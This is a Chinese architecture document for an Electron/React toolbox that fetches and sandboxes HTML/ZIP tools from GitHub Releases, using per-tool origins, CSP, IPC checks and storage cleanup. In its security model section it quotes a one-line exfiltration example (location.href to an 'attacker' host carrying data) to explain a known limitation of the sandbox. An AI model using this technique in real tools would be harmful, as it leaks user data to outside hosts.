# 架构说明

## 1. 目标与约束

- **默认零工具**：应用不打包任何可运行工具，也不在初始化时自动安装示例；
- **Release 驱动**：工具目录、下载与更新从配置的 GitHub 仓库 Releases 获取；
- **格式统一**：ZIP 包与单文件 HTML 都遵循同一份元数据规范；
- **桌面优先，Web 可复用，移动端可适配**：核心规则不依赖 DOM/Node，工具运行面适合 WebView 容器；
- **本地优先**：已安装工具、目录缓存与设置只保存在用户设备上，唯一的外部数据源是 GitHub API。

## 2. 分层

```text
Alp0's tools/
├─ apps/toolbox/               React 19 + TypeScript + Vite 界面
│  ├─ src/lib/                 配置、缓存、IndexedDB、GitHub 请求、运行文档构建
│  ├─ src/hooks/               路由、目录、已安装工具
│  ├─ src/components/          展示组件
│  └─ src/pages/               我的工具 / 发现 / 设置 / 工具运行
├─ apps/desktop/               Electron 主进程、preload 与 GitHub 资产下载 IPC
├─ packages/tool-core/         平台无关领域层（Zod + fflate，无 DOM/Node API）
│  ├─ src/manifest.ts          元数据 schema、校验与错误
│  ├─ src/release.ts           Release 标签、资源名、目录解析
│  ├─ src/artifact.ts          ZIP/HTML 解析、构建自检、运行文件规范化
│  ├─ src/html-manifest.ts     HTML 内嵌元数据读写
│  └─ schema/tool.schema.json  由 schema 生成的 JSON Schema
├─ scripts/                    校验/构建/发布 CLI
├─ templates/                  可复制的工具源模板
├─ tools/                      待发布工具源（初始为空）
├─ docs/                       规范与流程文档
└─ .github/workflows/          CI 与手动发布
```

界面状态与平台行为集中在 `apps/toolbox`，目录协议、版本比较、校验与打包逻辑集中在
`@alp0/tool-core`。未来 Android/HarmonyOS 端可以原样复用后者，只需替换存储、网络与 UI 适配器。

## 3. 数据流

### 3.1 同步目录

```mermaid
sequenceDiagram
  participant UI as React UI
  participant Hook as useCatalog
  participant GH as GitHub Releases API
  participant Cache as localStorage

  UI->>Hook: 应用启动 / 点击同步
  Hook->>GH: GET /repos/{owner}/{repo}/releases?per_page=100&page=N
  GH-->>Hook: Release 列表
  Hook->>Hook: parseToolRelease()
  Note over Hook: 标签、隐藏 manifest 标记、资源名<br/>任一不符合规范则忽略
  Hook->>Hook: selectLatestReleases()<br/>每个 id 取最新稳定 SemVer
  Hook->>Cache: 写入带版本号的目录缓存
  Hook-->>UI: entries / loading / error / skipped
```

- ZIP/HTML 资产下载地址来自 Release 的 `browser_download_url`；桌面端由 Electron 主进程下载（见 3.5）；
- 未配置 Token 时受 GitHub API 60 次/小时限制，缓存用于离线/失败时回退；
- 预发布与不规范的 Release 不会进入默认目录，后者会以“已忽略 N 个”提示。

### 3.2 安装和更新

```mermaid
flowchart LR
  A[选择 Release] --> B[下载 artifact]
  B --> C[inspectToolArtifact]
  C --> D{metadata 与目录一致?}
  D -- 否 --> X[报错，不落盘]
  D -- 是 --> E[prepareRuntimeFiles]
  E --> F[(IndexedDB tools / files)]
  F --> G[刷新“我的工具”]
```

更新只是同一 `id` 的版本替换：保留 `installedAt`，替换 manifest 与文件。

### 3.3 本地导入

```mermaid
flowchart LR
  A[ZIP / HTML 文件] --> B[inspectToolArtifact]
  B --> C{有合法元数据?}
  C -- 是 --> D[预填元数据表单]
  C -- 否 --> E[生成草稿 + 提示补全]
  D --> F[validateImportForm]
  E --> F
  F --> G[prepareRuntimeFiles]
  G --> H[(IndexedDB)]
```

导入不会绕过规范：即使文件缺少元数据，也通过表单生成一份符合 v1 的 manifest 后才保存。

### 3.4 运行工具

工具打开有两条路径：桌面版使用按工具隔离的原生源，浏览器预览使用自包含的降级文档。

#### 桌面版：按工具分配独立源

```mermaid
flowchart TD
  A[IndexedDB files] --> B[preload -> mountTool IPC]
  B --> C[主进程校验 ID、入口、路径、数量与体积]
  C --> D[写入 userData/tool-runtime/id]
  D --> E[iframe src = app://tool-id.alp0tool/entry]
  E --> F[protocol handler 原始提供文件<br/>无 network 时附带 CSP 响应头]
  F --> G[工具按标准 Web 方式运行]
  G --> H[ES module / fetch / XHR / Worker<br/>localStorage / sessionStorage / IndexedDB]
```

- 每个工具得到稳定且互不相同的源 `app://tool-<id>.alp0tool`；工具箱自己是 `app://bundle`。
  两者 scheme 相同但 host 不同，因此是跨源关系。
- 打开工具时，渲染进程从 IndexedDB 读取文件并调用 `alp0:mount-tool`；主进程把包写入
  `userData/tool-runtime/<id>`（先写临时目录再替换），随后 iframe 直接加载工具入口。
  工具更新时重新挂载文件，但保留同源源存储。
- iframe 带 `allow-scripts allow-forms allow-modals allow-same-origin`（按权限追加 `allow-downloads`），
  仍不含 `allow-top-navigation` 或 `allow-popups`。因为工具源与工具箱源不同，`allow-same-origin` 只让工具
  访问自己的源和存储，不能访问工具箱。
- 主进程的 `app` 协议处理程序直接按原始路径返回文件：HTML 不再内联，`fetch`、XHR、动态 import、动态插入的
  脚本/样式/图片、Worker 与包内子页面都走 Chromium 原生加载。未声明 `network` 时，所有工具响应都带 CSP
  响应头，只允许工具自身源、`data:` 与 `blob:`；响应头也加在脚本上，Worker 因而继承同一策略。
- 桌面端还为工具提供原生 `localStorage`、`sessionStorage`、`IndexedDB`。存储归属于工具源，
  不写进 `tool-runtime` 文件镜像本身。

#### 浏览器预览：自包含降级文档

```mermaid
flowchart TD
  A[IndexedDB files] --> B[buildRuntimeDocument]
  B --> C[内联 CSS/JS/图片/CSS url/@import<br/>注入运行时 bridge]
  C --> D[无 network 权限? 是 -> 注入 CSP meta]
  D --> E[Blob URL 写入 sandboxed iframe]
  E --> F[工具 fetch 本地文件]
  F --> G[postMessage 请求]
  G --> H[父页面只响应本 iframe、本工具的 files]
  H --> F
```

浏览器预览为什么不用 Service Worker 或 `allow-same-origin`：

- 在 Chromium 中，带 `sandbox` 属性的 iframe 导航会绕过同源 Service Worker；
- 若给 iframe 加 `allow-same-origin` 以便被 Service Worker 接管，工具就能访问工具箱的本地数据，违反隔离目标。

桌面版因此改为给每个工具一个独立的自定义源，由主进程直接提供文件；这样 `allow-same-origin` 只开放工具源，
同时获得原生模块、动态资源与存储能力。浏览器预览仍把一个无 same-origin 权限的 Blob 文档放入 sandbox：

- 不依赖 Service Worker，不要求 HTTPS 工具主机；
- iframe 不带 `allow-same-origin`，工具获得 opaque origin，没有工具存储；
- ZIP 中的多文件资源通过静态内联 + 受限本地 fetch bridge 工作；
- 相对模块 import、XHR、动态脚本加载等不被支持，在规范中明确列为限制。

### 3.5 桌面下载桥

GitHub 的 Release 下载地址（`github.com/.../releases/download/...`）会重定向到
`release-assets.githubusercontent.com`，最终响应不包含浏览器可用的 CORS 头。因此普通网页无法用
`fetch` 读取 Release 资产；这与 GitHub API 本身允许跨域是两回事。

桌面端通过最小化的 Electron 边界解决：

```mermaid
sequenceDiagram
  participant R as React 渲染进程
  participant P as preload(contextBridge)
  participant M as Electron 主进程
  participant GH as GitHub Release 资产

  R->>P: window.alp0Desktop.downloadBytes(url)
  P->>M: ipcRenderer.invoke('alp0:download-release-asset', url)
  M->>M: 校验 URL 仅限 GitHub Release 下载路径
  M->>GH: net.fetch(url, { redirect: 'follow' })
  GH-->>M: 工具包字节
  M-->>P: Uint8Array
  P-->>R: Uint8Array
```

- 渲染进程保持 `contextIsolation: true`、`nodeIntegration: false`、`sandbox: true`；
- preload 只在顶层 frame 暴露 `window.alp0Desktop`，工具 iframe 不会得到该 API；
- IPC 处理函数检查 sender frame 为 `app://bundle/`，并验证 URL 属于 GitHub Releases 下载路径或
  GitHub Release asset API 路径；
- 资产读取、大小上限与错误映射在主进程完成；渲染进程仍会对下载到的包做元数据一致性校验。
- `pnpm package:desktop` 会把本地 Electron 运行时与 `apps/toolbox/dist` 组装成 `release/` 下的便携目录
  （`resources/app/web`），无需额外打包依赖；该目录不入库，macOS 打包需要后续使用专用打包器。

浏览器预览（`pnpm dev` / `pnpm preview`）没有这一桥接，所以只能本地导入与运行、浏览目录；界面会提示改用
`pnpm desktop`。这属于有意设计的降级，而不是静默失败。

### 3.6 桌面工具挂载与清理

- preload 只在顶层 frame 暴露 `alp0Desktop.mountTool` 与 `alp0Desktop.deleteTool`；IPC 再次检查 sender 为
  `app://bundle/`，工具 ID、HTML 入口、相对路径、文件数量和总字节数（3000 个文件 / 220 MiB）。
- 文件先写入临时目录，再整体替换 `userData/tool-runtime/<id>`；只有写入成功后才在内存中登记该工具，并为
  `app://tool-<id>.alp0tool` 提供文件。IndexedDB 仍是本机工具安装记录的来源，文件镜像只是运行时副本，
  每次打开都会重新挂载。
- 工具协议处理程序按原始路径返回文件（`Cache-Control: no-store`、正确 MIME、`Range`/`HEAD`、防路径穿越），
  无网络权限时附加 CSP。`__alp0_cleanup__` 页面独立于文件挂载提供，用于清理源存储。
- **清理存储必须发生在正确的存储分区**：工具 iframe 嵌入在 `app://bundle` 顶层站点下，Chromium 会按顶层
  站点分区保存其 localStorage / IndexedDB。Electron 45 中直接调用
  `session.clearData({ origins: [...] })` 无法清除这种自定义源分区存储；因此删除工具时，主进程会在应用
  页面里临时创建一个隐藏的清理 iframe（仍位于 `app://bundle` 顶层站点），让清理页在工具源内清除
  localStorage、sessionStorage、IndexedDB 与 Cache Storage，并用带随机 token 的 postMessage 确认完成，
  然后再删除运行时目录。
- 主窗口禁止子 frame 导航回 `app://bundle`，避免工具把工具箱页面加载进自己的 iframe；顶层导航也只允许
  `app://bundle`，外部链接交给系统浏览器。
- 工具源不启用 Service Worker；Chromium 对 `app://` 自定义源的 cookie 不提供持久化。依赖 Service Worker
  或 cookie 的工具应改用 localStorage / IndexedDB，或在后续版本增加显式适配层。

## 4. 存储

### 4.1 localStorage

| 键 | 内容 |
| --- | --- |
| `alp0-toolbox:config:v1` | 仓库配置与可选只读 Token |
| `alp0-toolbox:catalog:v1:<owner/repo>` | Release 目录缓存（带 `fetchedAt` 与 `skipped`） |

都不是服务器状态；Token 不会随工具或 Release 发送。

### 4.2 IndexedDB

数据库 `alp0-toolbox`（版本 1）：

- `tools`：`{ id, manifest, source, installedAt, updatedAt }`；
- `files`：`{ id, files: Record<path, Uint8Array> }`。

`source` 区分 `release`（保存 repository / releaseTag / releaseUrl）与 `import`（保存原始文件名）。
两个 store 在一个事务里更新，删除/清空同样覆盖两者。

### 4.3 工具运行时存储（桌面版）

- 工具拥有独立源 `app://tool-<id>.alp0tool`；其 `localStorage`、`sessionStorage` 与 `IndexedDB` 由 Chromium
  原生保存，按工具源隔离，天然按顶层工具箱站点分区。数据跨应用重启和工具版本更新保留。
- 工具文件镜像位于 `userData/tool-runtime/<id>`，只是运行时副本；卸载/清空工具会删除它并清理工具源存储。
- 浏览器预览没有工具源，也不提供持久化工具存储；应用自身的 localStorage / IndexedDB 仍只属于
  `app://bundle`，工具无法访问。

## 5. 运行安全模型

- **iframe 沙箱**：
  - 桌面版：`allow-scripts allow-forms allow-modals allow-same-origin`，`downloads` 权限追加
    `allow-downloads`；
  - 浏览器预览：`allow-scripts allow-forms allow-modals`，`downloads` 权限追加 `allow-downloads`；
  - 两者都不授予 `allow-popups`、顶层导航，也不使用 `allow-same-origin` 访问工具箱源。
- **源隔离**：
  - 桌面版工具源是 `app://tool-<id>.alp0tool`，与工具箱 `app://bundle` 和其他工具均跨源。
    工具的 `allow-same-origin` 只允许访问自己的源、DOM 与 localStorage / IndexedDB；
    它读取父页面 DOM、工具箱 localStorage/IndexedDB 或 cookie 时会被同源策略阻止。
  - 浏览器预览是 opaque origin，既不能读取工具箱数据，也没有自己的持久化存储。
  - 主进程只会向工具源提供已挂载工具的包文件；协议 handler 校验路径并拒绝路径穿越。
- **网络策略**：
  - 桌面版未声明 `network` 时，对所有工具响应下发 CSP：只允许工具自身源、`data:`、`blob:`，
    `connect-src` 也只允许自身源与 `data:`/`blob:`；外部脚本、样式、图片、字体、媒体以及
    `fetch` / XHR / WebSocket / EventSource 被阻止。脚本响应也带该 CSP，Worker 继承同一策略。
  - 浏览器预览未声明 `network` 时，在文档 `<head>` 注入只允许 inline/data/blob 与本地 bridge 的 CSP。
  - 两种模式中“无网络权限”都不能可移植地禁止页面导航；恶意工具仍可能用
    `location.href = "https://attacker/?data=..."` 把数据带到外部。因此发布仓库应只收录可信工具，
    导入未知 HTML/ZIP 前请自行审计。
- **运行时边界**：
  - 工具文档无法使用 `file://`、Node.js 或工具以外的文件路径；桌面版的文件读取由主进程在挂载时完成。
  - 主进程只在顶层 frame 暴露 preload API，工具 iframe 不得到 `window.alp0Desktop`；
    IPC 校验 sender frame、工具 ID、入口和文件路径。主窗口只允许顶层导航到 `app://bundle`，
    外部链接交给系统浏览器，并阻止子 frame 导航回 `app://bundle`。
  - 工具源存储按工具隔离；删除或清空工具时使用顶层站点下的清理 iframe 清除工具存储，避免分区存储残留。
  - 桌面版保留工具自带的 CSP 与 `<base>`，无网络时额外叠加响应头 CSP；浏览器预览会移除这些内容，
    由运行时接管。
- **浏览器预览的本地 bridge**：只响应 `event.source` 为当前 iframe 的请求，并且只查询**当前工具**的文件表；
  只支持 GET/HEAD。

安全边界与已知限制：

- 桌面版自定义 `app://` 源目前不持久化 cookie，也不启用 Service Worker；工具应使用 localStorage /
  sessionStorage / IndexedDB 保存本地状态。
- 工具代码有 `eval` 等能力（CSP 允许），这是运行任意工具所必需的能力；工具箱不是不可信代码的通用执行环境。
- 发布物没有签名或发布者身份验证；本地导入文件也应来自可信来源。

## 6. 目录与状态管理

- 路由：`#/installed`、`#/discover`、`#/settings`、`#/tool/<id>`；不引入路由库；
- 目录：`useCatalog(repository, token)` 负责缓存优先加载、自动刷新（10 分钟）、手动刷新和清除缓存；
- 已安装：`useInstalled()` 读取 IndexedDB，所有写操作完成后刷新列表；
- 全局操作状态：按工具 `id` 追踪 `install / remove / import` 忙碌状态，避免并发覆盖；
- Toast：成功/失败/信息三态，错误停留更久。
- 平台桥：`src/lib/platform.ts` 在检测到 `window.alp0Desktop` 时走 Electron IPC（下载资产、挂载工具、
  清理工具数据），否则回退到浏览器 `fetch` 与自包含 Blob 运行时。浏览器回退会在错误信息里说明 CORS 限制，
  `DiscoverPage` 会显示预览模式提示，`ToolRuntimePage` 根据是否存在 `mountTool` 选择原生源或降级运行时。

## 7. 测试和构建

- 核心包：Vitest，覆盖 schema、SemVer、Base64、HTML 元数据、Release 解析、ZIP/HTML 产物与路径安全；
- 应用：Vitest + happy-dom，覆盖导入表单规则、运行文档构建器、平台桥（下载/挂载/清理、原生工具 URL）、
  sandbox 参数、格式化/搜索/路由辅助函数；
- 根命令：
  - `pnpm typecheck`：所有工作区包 + 脚本；
  - `pnpm syntax:desktop`：检查 Electron 主进程/preload/打包脚本语法；
  - `pnpm test`：核心包 + 应用单测；
  - `pnpm build`：生产构建；
  - `pnpm validate:tools`：校验并构建 `tools/` 中的全部工具源。
- 开发时浏览器端验证（Edge Chromium + Playwright）覆盖：导入 ZIP/HTML、缺少元数据补全、本地 fetch bridge、
  iframe 隔离与 CSP、Release 安装/更新（目录 API 与资产均使用路由模拟）；
- Electron 桌面端验证：真实公开 GitHub Release 资产下载、preload 边界、独立工具源、ES module 与动态 import、
  fetch/XHR/Range、动态脚本/样式/图片、Worker、localStorage/sessionStorage/IndexedDB、
  CSP 拦截外部连接、跨重启持久化、移除工具后的存储清理、剪贴板权限与便携打包版启动。
  端到端脚本不随默认测试命令发布。

## 8. 移动端计划（Android / HarmonyOS）

当前架构已经为移动端预留三条边界：

1. **`@alp0/tool-core`**：纯 TypeScript 领域包，包含规范、版本、打包与 Release 协议；
   可通过 JS runtime/桥接复用，或在 ArkTS/Kotlin 侧按同一 JSON Schema 与规则重写。
2. **工具格式不变**：ZIP/HTML 工具在移动端运行于 WebView/Web 组件，不需要为每个工具单独移植 UI。
3. **平台适配器**：应用存储、GitHub fetch 和工具运行容器替换为移动端原生存储、平台 HTTP 与
   WebView/Web 组件；工具运行容器需要复现桌面端的“每工具独立源 + 可清理存储”模型。

建议演进：

- 短期：用 Android WebView / HarmonyOS `Web` 组件嵌入当前工具箱页面，用原生外壳补上文件选择、存储和更新，
  并为每个工具建立独立源（本地 HTTP 服务、自定义 scheme 或平台支持的等价机制）；
- 中期：把工具源挂载约定、清理协议与运行文档构建器（浏览器降级用）抽成 `@alp0/tool-runtime`，
  不依赖 React，网页、桌面和 WebView 复用；
- 长期：原生 UI（React Native/ArkUI）只复用 `@alp0/tool-core` 与工具运行器；平台特有能力（通知、剪贴板、
  文件系统、后台更新）做成显式权限与宿主 API，而不是放进工具页面。

移动端的额外注意点：

- 移动浏览器/WebView 对 sandbox、Blob URL、下载、剪贴板和文件选择行为存在差异，需要在目标 WebView 上做矩阵测试；
- 目录缓存和已安装工具应迁移到原生存储，避免 WebView 数据被清理导致安装丢失；
- 工具的 localStorage / IndexedDB 需要按工具源或 WebView 存储分区隔离；移除工具时按与桌面版相同的
  “先清源存储、再删文件镜像”顺序清理，避免残留；
- 系统级网络权限可以在宿主层加强工具级“无网络”承诺，弥补网页 CSP 无法禁止页面导航的缺口；
- 移动端原生网络栈同样不受浏览器 CORS 限制，可直接从 Releases 下载资产，不需要复刻桌面 IPC；
- 发布协议与 `minToolboxVersion` 可直接沿用，移动端只需实现自己的目录读取器。
